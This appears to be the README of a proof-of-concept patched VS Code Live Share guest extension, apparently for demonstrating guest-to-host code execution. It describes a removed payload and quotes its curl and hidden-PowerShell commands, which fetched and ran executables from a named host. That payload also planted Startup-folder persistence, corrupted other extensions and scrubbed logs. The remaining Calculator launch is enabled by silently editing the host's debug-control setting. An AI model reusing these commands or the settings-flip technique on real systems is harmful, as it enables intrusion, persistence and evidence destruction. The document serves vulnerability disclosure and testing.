# Live Share 1.1.123 — calc-only guest build

De-weaponized build of the guest-side Live Share extension used for the guest → host
code-execution PoC. Everything the old payload did has been removed; the only executable
behaviour that remains is a single, fixed Calculator launch on the host.

```
ms-vsliveshare.vsliveshare-1.1.123/extension.js
  = stock Microsoft bundle (sha256 9980b8ab…7006a)
  + one 2,739-character block (status-bar item + fixed Calculator launch)
```

No downloader, no persistence, no registry writes, no extension patching, no log
deletion, no user or workspace enumeration, and no operator-supplied command text.

## What was removed

All of it lived in a single injected block at the `WorkspaceProvider.readDirectory`
boundary of `extension.js` (15,143 characters, two duplicated copies):

| Old command / helper | Behaviour that was removed |
| --- | --- |
| `livesharepoc.rceThisDevice` ("RCE this device") | Enumerated `C:\Users\*` through the Live Share file service and wrote `poc-calc.bat` into every profile's `AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\` — persistence that ran `calc.exe` at the next sign-in. |
| `livesharepoc.corruptExtensions` ("Corrupt Extensions") | Walked every profile's `.vscode\extensions`, resolved each extension's `main` entry point and appended a `LS-POC-CORRUPT` stub that ran `curl -s -o %temp%\output.exe https://odd-dream-2644[.]staraledreamer[.]workers[.]dev/output.exe && %temp%\output.exe` on activation. |
| `livesharepoc.liveCalc` ("run (host)") | Flipped `liveshare.allowGuestDebugControl` in the host workspace, then used `DebuggerHostService.launchDebugSession` to run hidden PowerShell (`-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden`) that downloaded `thedream.exe` from `odd-dream-2644[.]staraledreamer[.]workers[.]dev` to `%TEMP%\output.exe` and started it hidden. |
| evidence scrubbing | After the launch, recursively deleted `AppData\Roaming\Code\logs`, `.vscode-liveshare\Logs`, `.vscode-liveshare\Diagnostics`, `.vscode-liveshare\Crashpad\logs` and `%TEMP%\output.exe` **for every local user profile**. |
| `__T`, `__users`, `__recon`, `__rm` | Path-traversal constant (`/../../..`), user enumeration, directory listing and recursive delete helpers used by the three commands above. |

The removal is exact: excising the block reproduces the stock bundle byte-for-byte, which is
what `verify_calc_only.cjs` re-checks on every run.

## What it does now

A single status-bar item appears in the guest window:

```
$(rocket) Open Calculator (host)     command: livecalc.openOnHost
```

On click it:

1. reads the host workspace `/.vscode/settings.json`;
2. if the file is strict JSON and `liveshare.allowGuestDebugControl` is not already `true`,
   sets that one key (a JSON-with-comments file is left untouched);
3. sends `DebuggerHostService.launchDebugSession` with one hard-coded configuration:

   ```
   runtimeExecutable: C:\Windows\explorer.exe
   runtimeArgs:       ["shell:AppsFolder\Microsoft.WindowsCalculator_8wekyb3d8bbwe!App"]
   ```

   No argument is taken from the operator, the workspace or the host. Up to 8 attempts,
   700 ms apart, while the host reloads its settings;
4. restores the settings file byte-for-byte, or deletes it again if this block created it;
5. writes a local trail to `%TEMP%\liveshare-calc-only.log` and shows an information or
   warning message.

## Install

1. Close VS Code.
2. Copy `ms-vsliveshare.vsliveshare-1.1.123` into `%USERPROFILE%\.vscode\extensions\`
   (remove or rename any existing folder of the same name first).
3. Start VS Code on the **guest** machine and join the Live Share session.
4. Click **Open Calculator (host)** in the status bar.

The host runs its own Live Share build; only the guest needs this one.

## Verify

```
node verify_calc_only.cjs          # integrity of the shipped tree
node make_calc_only.cjs --self-test # handler logic against mocks, no network, no disk writes
```

`verify_calc_only.cjs` output on the shipped tree:

```
size:   1823513 chars
sha256: e35714921c2d9368fb4e381b16dae9287a7ea8d05b14b2ea23439276c5903a3c

PASS  bundle parses
PASS  no legacy command namespace
PASS  no legacy button guards
PASS  no extension corruption marker
PASS  no PowerShell downloader
PASS  no shell downloader
PASS  no payload host
PASS  no dropped artifact
PASS  no hidden Start-Process
PASS  no Startup persistence path
PASS  no log scrubbing targets
PASS  no legacy recon helpers
PASS  exactly one calc block                found 1
PASS  one fixed Calculator target
PASS  one runtime executable
PASS  no free-form argv handling in block
PASS  no download API in block
PASS  bundle == stock + one block           base 9980b8ab7e756b00 stock 9980b8ab7e756b00
PASS  manifest hash matches bundle          manifest e35714921c2d9368
```

`make_calc_only.cjs --self-test` exercises the injected block with a mocked VS Code API and
file service and asserts: one launch request with the fixed target, settings enabled and then
byte-restored, created settings file removed, and settings restored plus a warning when the
host rejects the launch.

## Package contents

```
README.md
make_calc_only.cjs                       reproducible builder (strip payload, inject block, self-test)
verify_calc_only.cjs                     verifier (markers, block, stock diff, manifest hash)
stock-extension.js                       pristine Microsoft bundle used as the diff baseline
ms-vsliveshare.vsliveshare-1.1.123/      patched extension tree (drop-in)
```

## Notes and limitations

- The settings flip needs the host's `.vscode/settings.json` to be strict JSON. With comments
  or trailing commas the block leaves the file alone and the launch only succeeds if the host
  already had `liveshare.allowGuestDebugControl` enabled.
- The host will briefly show a `node` debug session; the adapter cannot attach to
  `explorer.exe`, so a debug error notification may appear after Calculator is already open.
- Verified here: bundle integrity, exact payload excision, static absence of every removed
  capability, and the handler's behaviour against mocks. Not verified here: a live two-client
  Live Share session on this machine.
- The host-visible side effect is limited to one temporary settings edit (restored) and one
  process launch. The host's own settings, extensions, Startup folder and logs are untouched.
